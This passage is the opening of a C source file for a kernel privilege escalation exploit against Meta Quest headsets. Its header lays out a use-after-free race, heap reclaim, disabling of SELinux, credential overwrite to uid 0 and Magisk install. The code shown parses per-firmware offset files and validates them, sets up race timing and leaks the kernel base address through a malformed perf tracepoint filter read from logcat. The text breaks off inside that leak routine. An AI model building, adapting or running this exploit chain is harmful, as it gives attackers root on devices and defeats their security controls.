/*
 * macaron - CVE-2026-98276 local privilege escalation for Meta Quest 3 / 3S (5.10)
 *           and Quest 2 / Quest Pro (4.19).
 *
 * Two-phase chain:
 *   Phase 1: race SIOCGSTAMPNS against bind() to drop SOCK_RCU_FREE, park the RX path
 *            in a cBPF SKF_AD_NLATTR loop, free the victim and reclaim its order-3
 *            UDP slab page with io_uring SQEs (5.10) or a 32 KB AF_UNIX
 *            SOCK_STREAM page-fragment skb (4.19) holding a fake sock.  RX calls
 *            sk_data_ready = udp_lib_unhash.cfi_jt, whose two hlist deletions make
 *            selinux_state permissive (enforcing=0) while keeping it initialized.
 *   Cred leak: perf kmem:kmem_cache_alloc tracepoint leaks the address of a freshly
 *            committed cred from a raw SYS_setuid(2000).
 *   Phase 2: the same fake-sock writes set cred->cap_effective and cap_permitted to
 *            controlled pointer values (granting CAP_SETGID/CAP_SETUID etc.); the
 *            loop then calls setgid(0)/setuid(0) and becomes uid 0.
 *   Phase 3 (4.19 Quest 2 / Quest Pro only): a second fake-sock hit raises
 *            cred->cap_bset and cred->cap_inheritable to writable pointer values whose
 *            address bits form the capability mask.  A root exec derives its
 *            permitted/effective sets from cap_bset|cap_inheritable, so the root child
 *            shell retains CAP_SYS_ADMIN/CAP_DAC_OVERRIDE and Magisk post-ex can run.
 *   Post-ex (cleanup): as root, reload the SELinux policy (normal SID-preserving path)
 *            which restores policycap[] / android_netlink_* exactly, then setenforce 1.
 *            With -M, Singularity Magisk (tmpfs, no boot patch) is started first; its
 *            magiskpolicy --live performs that policy reload and MagiskSU is granted.
 *
 * All kernel-build-specific offsets/struct layouts come from a target JSON passed
 * with -t <target.json|targets-dir> (a directory is auto-filtered by
 * ro.build.version.incremental).  Use tools/gather_target.py to create one from a
 * boot image; adding a firmware target needs no rebuild.
 */
#define _GNU_SOURCE
#include <arpa/inet.h>
#include <dirent.h>
#include <errno.h>
#include <fcntl.h>
#include <limits.h>
#include <linux/filter.h>
#include <linux/io_uring.h>
#include <linux/perf_event.h>
#include <netinet/in.h>
#include <pthread.h>
#include <sched.h>
#include <signal.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <sys/prctl.h>
#include <sys/resource.h>
#include <sys/socket.h>
#include <sys/stat.h>
#include <sys/syscall.h>
#include <sys/system_properties.h>
#include <sys/timerfd.h>
#include <sys/wait.h>
#include <time.h>
#include <unistd.h>

#ifndef SIOCGSTAMPNS
#define SIOCGSTAMPNS 0x8907
#endif
#ifndef SO_TIMESTAMP_OLD
#define SO_TIMESTAMP_OLD 29
#endif
#ifndef SKF_AD_OFF
#define SKF_AD_OFF (-0x1000)
#endif
#ifndef SKF_AD_NLATTR
#define SKF_AD_NLATTR 12
#endif
#ifndef __NR_io_uring_setup
#define __NR_io_uring_setup 425
#endif
#ifndef MSG_NOSIGNAL
#define MSG_NOSIGNAL 0x4000
#endif
#ifndef PR_CAPBSET_READ
#define PR_CAPBSET_READ 23
#endif
#ifndef PR_GET_SECUREBITS
#define PR_GET_SECUREBITS 27
#endif

#define CAP_TABLE_LAST 37
#define CAP_LOW_MASK (((uint64_t)1 << (CAP_TABLE_LAST + 1)) - 1)

/* ------------------------------------------------------------------ */
/* embedded build inputs                                               */
/* ------------------------------------------------------------------ */

/* post-ex assets linked via llvm-objcopy -I binary (see build.sh) */
extern const unsigned char _binary_singularity_Magisk_apk_start[];
extern const unsigned char _binary_singularity_Magisk_apk_end[];
extern const unsigned char _binary_singularity_magisk_sh_start[];
extern const unsigned char _binary_singularity_magisk_sh_end[];
extern const unsigned char _binary_postex_sh_start[];
extern const unsigned char _binary_postex_sh_end[];

#define PROOF_PATH             "/data/local/tmp/macaron_root_proof"
#define POSTEX_APK_PATH        "/data/local/tmp/singularity-Magisk.apk"
#define POSTEX_SINGULARITY_PATH "/data/local/tmp/singularity_magisk.sh"
#define POSTEX_SH_PATH         "/data/local/tmp/postex.sh"
#define POSTEX_LOG_PATH        "/data/local/tmp/postex.log"
#define POSTEX_DONE_PATH       "/data/local/tmp/postex_done"
#define POSTEX_PM_OUT_PATH     "/data/local/tmp/postex_pm_out"
#define SL_RESULT_PATH         "/data/local/tmp/sl_result"

#define MAX_POOL 2048
#define MAX_SPRAY 32

enum reclaim_mode {
	RECLAIM_AUTO = 0,
	RECLAIM_IO_URING = 1,
	RECLAIM_AF_UNIX = 2,
};

/* ------------------------------------------------------------------ */
/* target description (from targets/<name>.json)                       */
/* ------------------------------------------------------------------ */

struct macaron_target {
	char name[96];
	char build_incremental[64];
	char kernel_release[96];

	uint64_t text_static;
	uint64_t ctype;
	uint64_t sk_data_ready_target;
	uint64_t udp_prot;
	uint64_t init_net;
	uint64_t selinux_state;
	uint64_t modprobe_path;
	uint64_t prepare_creds;
	uint64_t kmem_cache_alloc;
	uint64_t prepare_creds_alloc_callsite;
	uint64_t kptr_restrict;

	uint64_t selinux_state_size;
	uint64_t selinux_enforcing;
	uint64_t selinux_initialized;

	char kaslr_leak_register[8];
	uint64_t kaslr_alignment;
	int feature_cfi;
	int feature_io_uring;
	int feature_af_unix_stream;
	int feature_cap_bset_raise;

	uint64_t cred_size;
	uint64_t cred_alloc_size;
	uint64_t cred_securebits;
	uint64_t cred_cap_inheritable;
	uint64_t cred_cap_permitted;
	uint64_t cred_cap_effective;
	uint64_t cred_cap_bset;

	uint64_t sock_skc_family;
	uint64_t sock_skc_portaddr_node;
	uint64_t sock_skc_prot;
	uint64_t sock_skc_net;
	uint64_t sock_skc_flags;
	uint64_t sock_skc_node;
	uint64_t sock_skc_refcnt;
	uint64_t sock_sk_receive_queue;
	uint64_t sk_buff_head_prev;
	uint64_t sk_buff_head_lock;
	uint64_t sock_sk_rmem_alloc;
	uint64_t sock_sk_forward_alloc;
	uint64_t sock_sk_rcvbuf;
	uint64_t sock_sk_filter;
	uint64_t sock_sk_data_ready;
	uint64_t sock_sk_reuseport_cb;
	uint64_t inet_cmsg_flags;
	uint64_t udp_sock_size;

	uint64_t fake_page_size;
	uint64_t fake_slot_size;
	uint64_t attr_len;

	/* tuning */
	int max_attempts;
	int pool_n;
	int scans;
	int spray;
	uint64_t close_delay_ns;
	uint64_t spin_base_ns;
	uint64_t spin_step_ns;
	uint64_t spin_period;
	uint64_t timeout_ns;
	uint64_t cap_addend;
	uint64_t init_ptr_addend;
	uint64_t scratch_addend;
	uint64_t v2_delta;
};
static struct macaron_target g_t;

/* ------------------------------------------------------------------ */
/* runtime state                                                       */
/* ------------------------------------------------------------------ */

static uint8_t *g_fake_page;
static uint8_t *g_attr_buf;
static uint64_t g_fake_page_size;
static uint64_t g_slot_size;
static uint64_t g_attr_len;

static int g_max_attempts = 200000;
static int g_pool_n = 512;
static int g_scans = 64;
static uint64_t g_close_delay_ns = 100000;
static uint64_t g_spin_base_ns = 1700;
static uint64_t g_spin_step_ns = 25;
static uint64_t g_spin_period = 21;
static uint64_t g_timeout_ns = 2000;
static int g_spray = 8;
static int g_reclaim_arg = RECLAIM_AUTO;
static int g_reclaim_mode = RECLAIM_AUTO;
static int g_verbose;
static int g_drop_uid = -1;
static int g_phase = 1;
static int g_magisk;
static const char *g_run_cmd;
static int g_do_reboot;
static uint64_t g_kbase;
static uint64_t g_freq;
static uint64_t g_cred_addr;
static uint64_t g_cap_val;
static uint64_t g_cap_mask_bset;
static uint64_t g_cap_securebits_val;
static uint64_t g_cap_expected_inh;
static int g_cap_signal_cap = -1;

static volatile int g_stop;
static int g_tfd = -1;
static int g_txfd = -1;

/* race coordination */
static volatile int g_cur_fd = -1;
static volatile unsigned int g_bounce_count;
static volatile int g_bfd = -1;
static volatile int g_arm_seq;
static volatile int g_done_seq;
static volatile int g_bret;
static volatile int g_berrno;
static volatile int g_binder_ready;
static volatile int g_race_req;
static volatile int g_race_done;
static volatile uint64_t g_spin_ns;
static volatile uint64_t g_timeout_ns_cur;

/* closer coordination */
static volatile int g_close_req;
static volatile int g_close_done;
static volatile int g_close_fd = -1;
static volatile uint64_t g_close_delay;
static volatile int g_send_seq;
static volatile uint64_t g_send_ts;
static volatile int g_spray_count;
static volatile int g_spray_fd[MAX_SPRAY];
static volatile void *g_spray_map[MAX_SPRAY];
static int g_unix_tx[MAX_SPRAY];
static int g_unix_rx[MAX_SPRAY];
static uint8_t *g_unix_drain;

/* ------------------------------------------------------------------ */
/* minimal JSON reader for target files                                */
/* ------------------------------------------------------------------ */

static const char *skip_ws(const char *p)
{
	while (*p == ' ' || *p == '\t' || *p == '\n' || *p == '\r')
		p++;
	return p;
}

static const char *skip_json_value(const char *p)
{
	p = skip_ws(p);
	if (*p == '"') {
		p++;
		while (*p) {
			if (*p == '\\' && p[1]) {
				p += 2;
				continue;
			}
			if (*p == '"')
				return p + 1;
			p++;
		}
		return NULL;
	}
	if (*p == '{' || *p == '[') {
		int depth = 0, in_str = 0;

		while (*p) {
			char c = *p;

			if (in_str) {
				if (c == '\\' && p[1]) {
					p += 2;
					continue;
				}
				if (c == '"')
					in_str = 0;
				p++;
				continue;
			}
			if (c == '"') {
				in_str = 1;
				p++;
				continue;
			}
			if (c == '{' || c == '[') {
				depth++;
			} else if (c == '}' || c == ']') {
				depth--;
				p++;
				if (depth == 0)
					return p;
				continue;
			}
			p++;
		}
		return NULL;
	}
	while (*p && *p != ',' && *p != '}' && *p != ']' && *p != ' ' &&
	       *p != '\t' && *p != '\n' && *p != '\r')
		p++;
	return p;
}

static int json_read_string(const char *p, char *out, size_t n)
{
	size_t i = 0;

	if (*p != '"')
		return -1;
	p++;
	while (*p && *p != '"') {
		char c = *p++;

		if (c == '\\' && *p) {
			char e = *p++;

			switch (e) {
			case 'n': c = '\n'; break;
			case 'r': c = '\r'; break;
			case 't': c = '\t'; break;
			case 'b': c = '\b'; break;
			case 'f': c = '\f'; break;
			case '"': c = '"'; break;
			case '\\': c = '\\'; break;
			case '/': c = '/'; break;
			case 'u':
				if (strlen(p) >= 4)
					p += 4;
				c = '?';
				break;
			default: c = e; break;
			}
		}
		if (n && i + 1 < n)
			out[i++] = c;
	}
	if (n)
		out[i] = 0;
	return *p == '"' ? 0 : -1;
}

/* Fetch a scalar at a dotted object path; strings are unescaped, numbers raw. */
static int json_get(const char *json, const char *path, char *out, size_t n)
{
	const char *p = skip_ws(json);
	char segment[160];
	const char *cur = path;

	if (*p != '{')
		return -1;
	p++;
	for (;;) {
		const char *dot = strchr(cur, '.');
		size_t slen = dot ? (size_t)(dot - cur) : strlen(cur);
		const char *q;
		int found = 0;

		if (slen == 0 || slen >= sizeof(segment))
			return -1;
		memcpy(segment, cur, slen);
		segment[slen] = 0;
		q = skip_ws(p);
		while (*q == '"') {
			char key[160];

			if (json_read_string(q, key, sizeof(key)) != 0)
				return -1;
			q = skip_json_value(q);
			if (!q)
				return -1;
			q = skip_ws(q);
			if (*q != ':')
				return -1;
			q = skip_ws(q + 1);
			if (!strcmp(key, segment)) {
				if (!dot) {
					if (*q == '"')
						return json_read_string(q, out, n);
					{
						const char *end = skip_json_value(q);
						size_t len;

						if (!end)
							return -1;
						len = (size_t)(end - q);
						if (len >= n)
							len = n - 1;
						memcpy(out, q, len);
						out[len] = 0;
						return 0;
					}
				}
				if (*q != '{')
					return -1;
				p = q + 1;
				found = 1;
				break;
			}
			q = skip_json_value(q);
			if (!q)
				return -1;
			q = skip_ws(q);
			if (*q == ',') {
				q = skip_ws(q + 1);
				continue;
			}
			if (*q == '}')
				break;
			return -1;
		}
		if (!found)
			return -1;
		cur = dot + 1;
	}
}

static int target_get_u64(const char *json, const char *path, uint64_t *out)
{
	char buf[160];
	char *end = NULL;
	unsigned long long v;

	if (json_get(json, path, buf, sizeof(buf)) != 0) {
		fprintf(stderr, "[-] target JSON missing %s\n", path);
		return -1;
	}
	errno = 0;
	v = strtoull(buf, &end, 0);
	if (errno || end == buf || (end && *end)) {
		fprintf(stderr, "[-] target JSON bad number at %s: '%s'\n", path, buf);
		return -1;
	}
	*out = (uint64_t)v;
	return 0;
}

static long long target_get_ll(const char *json, const char *path, long long def)
{
	char buf[160];

	if (json_get(json, path, buf, sizeof(buf)) != 0)
		return def;
	return strtoll(buf, NULL, 0);
}

static int target_apply_json(struct macaron_target *t, const char *json)
{
	char buf[256];

	memset(t, 0, sizeof(*t));
#define REQ(path, field) do { \
		if (target_get_u64(json, path, &t->field) != 0) \
			return -1; \
	} while (0)
	REQ("kernel.text_static", text_static);
	REQ("kernel.symbols.ctype", ctype);
	REQ("kernel.symbols.sk_data_ready_target", sk_data_ready_target);
	REQ("kernel.symbols.udp_prot", udp_prot);
	REQ("kernel.symbols.init_net", init_net);
	REQ("kernel.symbols.selinux_state", selinux_state);
	REQ("kernel.symbols.modprobe_path", modprobe_path);
	REQ("kernel.symbols.prepare_creds", prepare_creds);
	REQ("kernel.symbols.kmem_cache_alloc", kmem_cache_alloc);
	REQ("kernel.symbols.prepare_creds_alloc_callsite",
	    prepare_creds_alloc_callsite);
	REQ("kernel.symbols.kptr_restrict", kptr_restrict);
	REQ("structs.selinux_state.size", selinux_state_size);
	REQ("structs.selinux_state.fields.enforcing", selinux_enforcing);
	REQ("structs.selinux_state.fields.initialized", selinux_initialized);
	REQ("structs.cred.size", cred_size);
	REQ("structs.cred.alloc_size", cred_alloc_size);
	REQ("structs.cred.fields.cap_permitted", cred_cap_permitted);
	REQ("structs.cred.fields.cap_effective", cred_cap_effective);
	REQ("structs.sock_common.fields.skc_family", sock_skc_family);
	REQ("structs.sock_common.fields.skc_portaddr_node", sock_skc_portaddr_node);
	REQ("structs.sock_common.fields.skc_prot", sock_skc_prot);
	REQ("structs.sock_common.fields.skc_net", sock_skc_net);
	REQ("structs.sock_common.fields.skc_flags", sock_skc_flags);
	REQ("structs.sock_common.fields.skc_node", sock_skc_node);
	REQ("structs.sock_common.fields.skc_refcnt", sock_skc_refcnt);
	REQ("structs.sock.fields.sk_receive_queue", sock_sk_receive_queue);
	REQ("structs.sk_buff_head.fields.prev", sk_buff_head_prev);
	REQ("structs.sk_buff_head.fields.lock", sk_buff_head_lock);
	REQ("structs.sock.fields.sk_rmem_alloc", sock_sk_rmem_alloc);
	REQ("structs.sock.fields.sk_forward_alloc", sock_sk_forward_alloc);
	REQ("structs.sock.fields.sk_rcvbuf", sock_sk_rcvbuf);
	REQ("structs.sock.fields.sk_filter", sock_sk_filter);
	REQ("structs.sock.fields.sk_data_ready", sock_sk_data_ready);
	REQ("structs.sock.fields.sk_reuseport_cb", sock_sk_reuseport_cb);
	REQ("structs.inet_sock.fields.cmsg_flags", inet_cmsg_flags);
	REQ("structs.udp_sock.size", udp_sock_size);
	REQ("heap.fake_page_size", fake_page_size);
	REQ("heap.fake_slot_size", fake_slot_size);
	REQ("heap.attr_len", attr_len);
	REQ("exploit.cap_value_addend", cap_addend);
	REQ("exploit.init_ptr_addend", init_ptr_addend);
	REQ("exploit.scratch_addend", scratch_addend);
	REQ("exploit.v2_delta", v2_delta);
#undef REQ

	if (json_get(json, "name", buf, sizeof(buf)) != 0) {
		fprintf(stderr, "[-] target JSON missing name\n");
		return -1;
	}
	snprintf(t->name, sizeof(t->name), "%s", buf);
	if (json_get(json, "device.build_incremental", buf, sizeof(buf)) == 0)
		snprintf(t->build_incremental, sizeof(t->build_incremental), "%s", buf);
	if (json_get(json, "device.kernel_release", buf, sizeof(buf)) == 0)
		snprintf(t->kernel_release, sizeof(t->kernel_release), "%s", buf);
	if (json_get(json, "kernel.kaslr_leak_register", buf, sizeof(buf)) == 0)
		snprintf(t->kaslr_leak_register, sizeof(t->kaslr_leak_register), "%s", buf);
	else
		snprintf(t->kaslr_leak_register, sizeof(t->kaslr_leak_register), "x28");
	t->kaslr_alignment =
		(uint64_t)target_get_ll(json, "kernel.kaslr_alignment", 0x200000);
	if (json_get(json, "kernel.features.cfi", buf, sizeof(buf)) == 0 &&
	    !strcmp(buf, "true"))
		t->feature_cfi = 1;
	if (json_get(json, "kernel.features.io_uring", buf, sizeof(buf)) == 0 &&
	    !strcmp(buf, "true"))
		t->feature_io_uring = 1;
	if (json_get(json, "kernel.features.af_unix_stream", buf, sizeof(buf)) == 0 &&
	    !strcmp(buf, "true"))
		t->feature_af_unix_stream = 1;
	if (json_get(json, "kernel.features.cap_bset_raise", buf, sizeof(buf)) == 0 &&
	    !strcmp(buf, "true"))
		t->feature_cap_bset_raise = 1;
	if (t->feature_cap_bset_raise) {
		if (target_get_u64(json, "structs.cred.fields.securebits",
				   &t->cred_securebits) != 0 ||
		    target_get_u64(json, "structs.cred.fields.cap_inheritable",
				   &t->cred_cap_inheritable) != 0 ||
		    target_get_u64(json, "structs.cred.fields.cap_bset",
				   &t->cred_cap_bset) != 0) {
			fprintf(stderr, "[-] target %s enables cap_bset_raise but lacks "
				"cred securebits/cap_inheritable/cap_bset offsets\n",
				t->name);
			return -1;
		}
	}

	t->max_attempts = (int)target_get_ll(json, "exploit.max_attempts", 200000);
	t->pool_n = (int)target_get_ll(json, "exploit.pool", 512);
	t->scans = (int)target_get_ll(json, "exploit.scans", 64);
	t->close_delay_ns =
		(uint64_t)target_get_ll(json, "exploit.close_delay_us", 100) * 1000ULL;
	t->spray = (int)target_get_ll(json, "exploit.spray", 8);
	t->spin_base_ns = (uint64_t)target_get_ll(json, "exploit.spin_base_ns", 1700);
	t->spin_step_ns = (uint64_t)target_get_ll(json, "exploit.spin_step_ns", 25);
	t->spin_period = (uint64_t)target_get_ll(json, "exploit.spin_period", 21);
	t->timeout_ns = (uint64_t)target_get_ll(json, "exploit.timer_ns", 2000);

	if (t->kaslr_leak_register[0] != 'x' || t->kaslr_leak_register[1] == 0) {
		fprintf(stderr, "[-] target kernel.kaslr_leak_register is invalid\n");
		return -1;
	}
	if (t->kaslr_alignment < 0x1000 ||
	    (t->kaslr_alignment & (t->kaslr_alignment - 1)) != 0) {
		fprintf(stderr, "[-] target kernel.kaslr_alignment is invalid\n");
		return -1;
	}
	if (!t->feature_io_uring && !t->feature_af_unix_stream) {
		fprintf(stderr, "[-] target %s advertises neither io_uring nor "
			"AF_UNIX stream reclaim; cannot free/reclaim the order-3 UDP "
			"slab page.\n", t->name);
		return -1;
	}
	/* sanity checks: the chain relies on these layout/address properties */
	if (t->fake_slot_size != t->udp_sock_size) {
		fprintf(stderr, "[-] target heap.fake_slot_size (%#llx) != "
			"structs.udp_sock.size (%#llx)\n",
			(unsigned long long)t->fake_slot_size,
			(unsigned long long)t->udp_sock_size);
		return -1;
	}
	if (t->fake_slot_size < 1024 || t->fake_page_size < t->fake_slot_size ||
	    (t->fake_page_size & 4095) || t->fake_page_size > (16ULL << 20)) {
		fprintf(stderr, "[-] target has bad heap sizes (slot=%llu page=%llu)\n",
			(unsigned long long)t->fake_slot_size,
			(unsigned long long)t->fake_page_size);
		return -1;
	}
	if (t->attr_len < 64 || t->attr_len > (1ULL << 20)) {
		fprintf(stderr, "[-] target has bad heap.attr_len\n");
		return -1;
	}
	if (t->max_attempts <= 0 || t->pool_n < 64 || t->pool_n > MAX_POOL ||
	    t->scans < 0 || t->spray < 1 || t->spray > MAX_SPRAY ||
	    t->spin_period < 1) {
		fprintf(stderr, "[-] target has bad exploit tuning values\n");
		return -1;
	}
	if (t->selinux_state_size < 16 ||
	    t->selinux_enforcing + 8 > 16 ||
	    t->selinux_initialized + 8 > 16 ||
	    t->selinux_initialized <= t->selinux_enforcing) {
		fprintf(stderr, "[-] target selinux_state layout is incompatible with "
			"the two-write permissive/initialized strategy "
			"(size=%llu enforcing=%llu initialized=%llu)\n",
			(unsigned long long)t->selinux_state_size,
			(unsigned long long)t->selinux_enforcing,
			(unsigned long long)t->selinux_initialized);
		return -1;
	}
	if (t->cred_size == 0 || t->cred_alloc_size < t->cred_size ||
	    t->cred_cap_permitted + 8 > t->cred_size ||
	    t->cred_cap_effective + 8 > t->cred_size) {
		fprintf(stderr, "[-] target cred layout is invalid\n");
		return -1;
	}
	if (t->feature_cap_bset_raise) {
		if (t->cred_securebits + 8 > t->cred_size ||
		    t->cred_cap_inheritable + 8 > t->cred_size ||
		    t->cred_cap_bset + 8 > t->cred_size ||
		    t->cred_securebits + 4 != t->cred_cap_inheritable ||
		    t->cred_cap_inheritable == t->cred_cap_bset ||
		    t->cred_cap_inheritable == t->cred_cap_permitted ||
		    t->cred_cap_inheritable == t->cred_cap_effective ||
		    t->cred_cap_bset == t->cred_cap_permitted ||
		    t->cred_cap_bset == t->cred_cap_effective) {
			fprintf(stderr, "[-] target cap_bset_raise cred layout is invalid\n");
			return -1;
		}
		if (t->cred_alloc_size < t->cred_size + 16) {
			fprintf(stderr, "[-] target cred alloc has no safe mask scratch "
				"padding (size=%llu alloc=%llu)\n",
				(unsigned long long)t->cred_size,
				(unsigned long long)t->cred_alloc_size);
			return -1;
		}
	}
#define IN_SLOT(field, size) do { \
		if (t->field + (size) > t->fake_slot_size) { \
			fprintf(stderr, "[-] target field %s out of fake slot\n", #field); \
			return -1; \
		} \
	} while (0)
	IN_SLOT(sock_skc_family, 2);
	IN_SLOT(sock_skc_portaddr_node, 16);
	IN_SLOT(sock_skc_prot, 8);
	IN_SLOT(sock_skc_net, 8);
	IN_SLOT(sock_skc_flags, 8);
	IN_SLOT(sock_skc_node, 16);
	IN_SLOT(sock_skc_refcnt, 4);
	IN_SLOT(sock_sk_receive_queue, 24);
	IN_SLOT(sock_sk_rmem_alloc, 4);
	IN_SLOT(sock_sk_forward_alloc, 4);
	IN_SLOT(sock_sk_rcvbuf, 4);
	IN_SLOT(sock_sk_filter, 8);
	IN_SLOT(sock_sk_data_ready, 8);
	IN_SLOT(sock_sk_reuseport_cb, 8);
	IN_SLOT(inet_cmsg_flags, 2);
#undef IN_SLOT
	if (t->sk_buff_head_prev + 8 > 24 || t->sk_buff_head_lock + 4 > 24) {
		fprintf(stderr, "[-] target sk_buff_head layout is invalid\n");
		return -1;
	}
	if (t->cap_addend + t->v2_delta + 8 > 256 ||
	    t->init_ptr_addend + 8 > 256 || t->scratch_addend + 8 > 256 ||
	    ((t->modprobe_path + t->cap_addend) & 0xFF) != 0xCF ||
	    ((t->modprobe_path + t->cap_addend + t->v2_delta) & 0xFF) != 0xEF ||
	    ((t->modprobe_path + t->init_ptr_addend) & 0xFF) != 0x01) {
		fprintf(stderr, "[-] target pointer addends are invalid for "
			"modprobe_path=%#llx\n",
			(unsigned long long)t->modprobe_path);
		return -1;
	}
	return 0;
}

static int select_reclaim_mode(int forced, struct macaron_target *t)
{
	int mode = forced;

	if (mode == RECLAIM_AUTO) {
		if (t->feature_af_unix_stream)
			mode = RECLAIM_AF_UNIX;
		else if (t->feature_io_uring)
			mode = RECLAIM_IO_URING;
	}
	if (mode == RECLAIM_IO_URING) {
		if (!t->feature_io_uring) {
			fprintf(stderr, "[-] target %s lacks io_uring; cannot use the "
				"SQE reclaim\n", t->name);
			return -1;
		}
		return RECLAIM_IO_URING;
	}
	if (mode == RECLAIM_AF_UNIX) {
		if (!t->feature_af_unix_stream) {
			fprintf(stderr, "[-] target %s does not advertise the AF_UNIX "
				"stream-order-3 reclaim\n", t->name);
			return -1;
		}
		if (t->fake_page_size != 0x8000) {
			fprintf(stderr, "[-] AF_UNIX reclaim requires a 32768-byte "
				"order-3 fake page; target fake_page_size=%#llx\n",
				(unsigned long long)t->fake_page_size);
			return -1;
		}
		return RECLAIM_AF_UNIX;
	}
	fprintf(stderr, "[-] target %s has no usable order-3 reclaim primitive\n",
		t->name);
	return -1;
}

static const char *reclaim_name(int mode)
{
	return mode == RECLAIM_AF_UNIX ? "af_unix_stream" : "io_uring_sqe";
}

static char *read_text_file(const char *path)
{
	FILE *f = fopen(path, "rb");
	long sz;
	char *buf;

	if (!f)
		return NULL;
	fseek(f, 0, SEEK_END);
	sz = ftell(f);
	fseek(f, 0, SEEK_SET);
	if (sz <= 0 || sz > (4L << 20)) {
		fclose(f);
		return NULL;
	}
	buf = malloc((size_t)sz + 1);
	if (!buf) {
		fclose(f);
		return NULL;
	}
	if (fread(buf, 1, (size_t)sz, f) != (size_t)sz) {
		free(buf);
		fclose(f);
		return NULL;
	}
	buf[sz] = 0;
	fclose(f);
	return buf;
}

static int load_json_file(const char *path)
{
	char *json = read_text_file(path);
	int rc;

	if (!json) {
		fprintf(stderr, "[-] cannot read target %s: %s\n", path,
			strerror(errno));
		return -1;
	}
	rc = target_apply_json(&g_t, json);
	free(json);
	if (rc == 0)
		printf("[*] loaded target JSON %s\n", path);
	return rc;
}

/*
 * -t accepts a target JSON file.  If it is a directory, every *.json in it is
 * inspected and the one whose device.build_incremental matches the connected
 * device is loaded (fuguquest-style target-directory auto-selection).
 */
static int load_target_arg(const char *arg)
{
	struct stat st;
	char device_build[PROP_VALUE_MAX] = {0};
	int rc;

	if (stat(arg, &st) != 0) {
		fprintf(stderr, "[-] target path %s: %s\n", arg, strerror(errno));
		return -1;
	}
	if (S_ISDIR(st.st_mode)) {
		DIR *d = opendir(arg);
		struct dirent *de;
		char match[PATH_MAX] = {0};
		int njson = 0;

		if (!d) {
			fprintf(stderr, "[-] cannot open target directory %s: %s\n",
				arg, strerror(errno));
			return -1;
		}
		__system_property_get("ro.build.version.incremental", device_build);
		while ((de = readdir(d)) != NULL) {
			size_t l = strlen(de->d_name);
			char path[PATH_MAX];
			char *json;
			char b[96];

			if (l <= 5 || strcmp(de->d_name + l - 5, ".json"))
				continue;
			snprintf(path, sizeof(path), "%s/%s", arg, de->d_name);
			json = read_text_file(path);
			if (!json)
				continue;
			njson++;
			if (device_build[0] &&
			    json_get(json, "device.build_incremental", b, sizeof(b)) == 0 &&
			    !strcmp(b, device_build)) {
				snprintf(match, sizeof(match), "%s", path);
				free(json);
				break;
			}
			free(json);
		}
		closedir(d);
		if (!match[0]) {
			fprintf(stderr, "[-] no target JSON in %s matches device build '%s' "
				"(%d JSON files scanned)\n", arg, device_build, njson);
			return -1;
		}
		printf("[*] auto-selected target %s for build %s\n", match,
		       device_build);
		return load_json_file(match);
	}
	rc = load_json_file(arg);
	if (rc != 0)
		return rc;
	__system_property_get("ro.build.version.incremental", device_build);
	if (device_build[0] && g_t.build_incremental[0] &&
	    strcmp(device_build, g_t.build_incremental)) {
		fprintf(stderr, "[-] target build %s != device build %s; refusing "
			"to run a firmware-specific target on the wrong device\n",
			g_t.build_incremental, device_build);
		return -1;
	}
	return 0;
}

/* ------------------------------------------------------------------ */
/* timing helpers                                                      */
/* ------------------------------------------------------------------ */

static inline uint64_t rd_cnt(void)
{
	uint64_t v;

	__asm__ volatile("isb; mrs %0, cntvct_el0" : "=r"(v));
	return v;
}

static inline uint64_t ticks_ns(uint64_t t)
{
	return (t * 1000000000ULL) / g_freq;
}

static inline uint64_t ns_ticks(uint64_t ns)
{
	return (ns * g_freq) / 1000000000ULL;
}

static void pin_cpu(int cpu)
{
	cpu_set_t set;

	CPU_ZERO(&set);
	CPU_SET(cpu, &set);
	if (sched_setaffinity(0, sizeof(set), &set) != 0) {
		perror("sched_setaffinity");
		exit(1);
	}
}

static void spin_ns(uint64_t ns)
{
	uint64_t t0 = rd_cnt();
	uint64_t ticks = ns_ticks(ns);

	while (rd_cnt() - t0 < ticks)
		__asm__ volatile("nop" ::: "memory");
}

static int read_int_file(const char *path)
{
	char buf[64] = {0};
	int fd = open(path, O_RDONLY);
	int n;

	if (fd < 0)
		return -1;
	n = (int)read(fd, buf, sizeof(buf) - 1);
	close(fd);
	if (n <= 0)
		return -1;
	return atoi(buf);
}

static int read_enforce(void)
{
	char buf[16] = {0};
	int fd = open("/sys/fs/selinux/enforce", O_RDONLY);
	int n;

	if (fd < 0)
		return -1;
	n = (int)read(fd, buf, sizeof(buf) - 1);
	close(fd);
	if (n <= 0)
		return -1;
	return atoi(buf);
}

/* ------------------------------------------------------------------ */
/* KASLR leak through the malformed perf tracepoint filter             */
/* ------------------------------------------------------------------ */

static int leak_kaslr(void)
{
	struct perf_event_attr pe;
	char *filter = NULL;
	FILE *fp = NULL;
	char line[2048];
	char needle[16];
	uint64_t x28 = 0;
	unsigned long long v;
	int id, fd, i, len, pos;
	int rc;

	id = read_int_file("/sys/kernel/tracing/events/sched/sched_switch/id");
	if (id < 0)
		id = read_int_file("/sys/kernel/debug/tracing/events/sched/sched_switch/id");
	if (id < 0) {
		fprintf(stderr, "[-] cannot read sched_switch tracepoint id\n");
		return -1;
	}
	filter = malloc(8192);
	if (!filter)
		return -1;
	pos = 0;
	for (i = 0; i < 255; i++) {
		len = snprintf(filter + pos, 8192 - (size_t)pos, "%scommon_pid==1",
			       i ? "||" : "");
		pos += len;
	}
	pos += snprintf(filter + pos, 8192 - (size_t)pos, "&&");

	memset(&pe, 0, sizeof(pe));
	pe.type = PERF_TYPE_TRACEPOINT;
	pe.size = sizeof(pe);
	pe.config = (uint64_t)id;
	pe.sample_period = 1;
	pe.wakeup_events = 1;
	pe.disabled = 1;
	pe.exclude_kernel = 1;
	pe.exclude_hv = 1;
	fd = (int)syscall(__NR_perf_event_open, &pe, 0, -1, -1, 0);
	if (fd < 0) {
		fprintf(stderr, "[-] perf_event_open errno=%d (%s)\n", errno,
			strerror(errno));
		free(filter);
		return -1;
	}
	rc = ioctl(fd, PERF_EVENT_IOC_SET_FILTER, filter);
	(void)rc;
	close(fd);
	free(filter);
	usleep(120000);

	fp = popen("logcat -b kernel -d -t 400 2>/dev/null", "r");
	if (!fp) {
		fprintf(stderr, "[-] popen(logcat) failed\n");
		return -1;
	}
	snprintf(needle, sizeof(needle), "%s:", g_t.kaslr_leak_register);
	while (fgets(line, sizeof(line), fp)) {
		char *p = strstr(line, needle);

		if (p && sscanf(p + strlen(needle), "%llx", &v) == 1)
			x28 = (uint64_t)v;
	}
	pclose(fp);
	if (!x28) {
